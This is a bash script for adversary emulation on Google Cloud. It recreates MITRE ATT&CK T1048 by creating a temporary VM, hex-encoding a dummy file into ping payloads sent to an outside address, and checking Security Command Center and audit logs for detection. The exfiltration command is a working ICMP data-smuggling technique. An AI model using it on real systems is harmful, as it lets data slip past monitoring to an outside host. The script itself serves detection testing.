#!/usr/bin/env bash
source "$(dirname "$0")/../common.sh"
# MITRE ATT&CK Active Simulation Script
# Technique: T1048 - Exfiltration Over Alternative Protocol
# Tactics: exfiltration
# 
# Description:
# Adversaries may steal data by exfiltrating it over a different protocol than that of the existing 
# command and control channel. This script simulates exfiltration over ICMP by encoding data 
# into ping payloads from a GCP VM.

PROJECT_ID="${PROJECT_SECURE:-mitre-secure}"
INSTANCE_NAME="mitre-exfil-test-$(date +%s)"
NETWORK_NAME="mitre-exfil-network-$(date +%s)"
REGION="us-east1"
ZONE="us-east1-b"

echo "====================================================================="
echo "Active Simulation for T1048 (Exfiltration Over Alternative Protocol)..."
echo "Tactics: exfiltration"
echo "====================================================================="

# Setup cleanup trap
cleanup() {
    echo "[*] Phase 3: Teardown - Cleaning up resources..."
    run_gcloud compute instances delete "${INSTANCE_NAME}" --zone="${ZONE}" --project="${PROJECT_ID}" || true
    run_gcloud compute firewall-rules delete "${NETWORK_NAME}-allow-ssh-iap" --project="${PROJECT_ID}" || true
    run_gcloud compute networks subnets delete "${NETWORK_NAME}-subnet" --region="${REGION}" --project="${PROJECT_ID}" || true
    run_gcloud compute networks delete "${NETWORK_NAME}" --project="${PROJECT_ID}" || true
}
trap cleanup EXIT

# 0. Infrastructure Setup
echo "[*] Phase 0: Setup - Creating temporary networking and VM instance..."
echo "[*] Creating network ${NETWORK_NAME}..."
run_gcloud compute networks create "${NETWORK_NAME}" --subnet-mode=custom --project="${PROJECT_ID}"

echo "[*] Creating subnet ${NETWORK_NAME}-subnet..."
run_gcloud compute networks subnets create "${NETWORK_NAME}-subnet" \
    --network="${NETWORK_NAME}" \
    --range="10.0.0.0/24" \
    --region="${REGION}" \
    --project="${PROJECT_ID}"

echo "[*] Creating firewall rule for IAP SSH..."
run_gcloud compute firewall-rules create "${NETWORK_NAME}-allow-ssh-iap" \
    --network="${NETWORK_NAME}" \
    --allow=tcp:22 \
    --source-ranges="35.235.240.0/20" \
    --project="${PROJECT_ID}"

echo "[*] Creating VM instance ${INSTANCE_NAME}..."
run_gcloud compute instances create "${INSTANCE_NAME}" \
    --zone="${ZONE}" \
    --machine-type="e2-micro" \
    --image-family="debian-11" \
    --image-project="debian-cloud" \
    --subnet="${NETWORK_NAME}-subnet" \
    --project="${PROJECT_ID}" \
    --metadata="enable-oslogin=TRUE" \
    --shielded-secure-boot \
    --shielded-vtpm \
    --shielded-integrity-monitoring \
    --no-address \
    --quiet

# Wait for instance to be ready
echo "[*] Waiting for instance to boot (30s)..."
sim_sleep 30

# 1. Execution (The Attack Simulation - Exfiltration Over ICMP)
echo "[*] Phase 1: Execution - Simulating exfiltration over ICMP..."
# We create a dummy sensitive file and exfiltrate it via ping payloads.
# 8.8.8.8 is used as a dummy destination.
# We encode the string 'SENSITIVE_DATA_EXFIL' into hex and send it.
EXFIL_COMMAND="echo 'SENSITIVE_DATA_EXFIL' > sensitive.txt && \
               xxd -p sensitive.txt | tr -d '\n' | fold -w 16 | \
               while read line; do ping -c 1 -p \$line 8.8.8.8; done"

echo "[*] Executing exfiltration command on VM..."
run_gcloud compute ssh "${INSTANCE_NAME}" \
    --zone="${ZONE}" \
    --project="${PROJECT_ID}" \
    --tunnel-through-iap \
    --command="$EXFIL_COMMAND" \
    --quiet \
    --ssh-flag="-o StrictHostKeyChecking=no"

# Give logs a few seconds to propagate
echo "[*] Waiting for telemetry to propagate (20s)..."
sim_sleep 20

# 2. Validation / Telemetry
echo "[*] Phase 2: Validation - Checking Cloud Audit Logs for telemetry..."
echo "[*] Detection: Security Command Center..."
query_scc_findings
echo "[*] Telemetry: Cloud Audit Log entries the detections match..."
query_technique_telemetry
# Check for SSH activity and command execution indicators
LOG_QUERY="(logName:\"cloudaudit.googleapis.com%2Factivity\" OR logName:\"cloudaudit.googleapis.com%2Fdata_access\") AND (protoPayload.methodName:\"osLogin\" OR protoPayload.methodName:\"SetMetadata\") AND (resource.labels.instance_id:\"${INSTANCE_NAME}\" OR protoPayload.resourceName:\"${INSTANCE_NAME}\")"

echo "[*] Querying Cloud Logging for session activity..."
run_gcloud logging read "${LOG_QUERY}" --project="${PROJECT_ID}" --limit=5

echo "[+] Active simulation execution and validation complete for T1048."
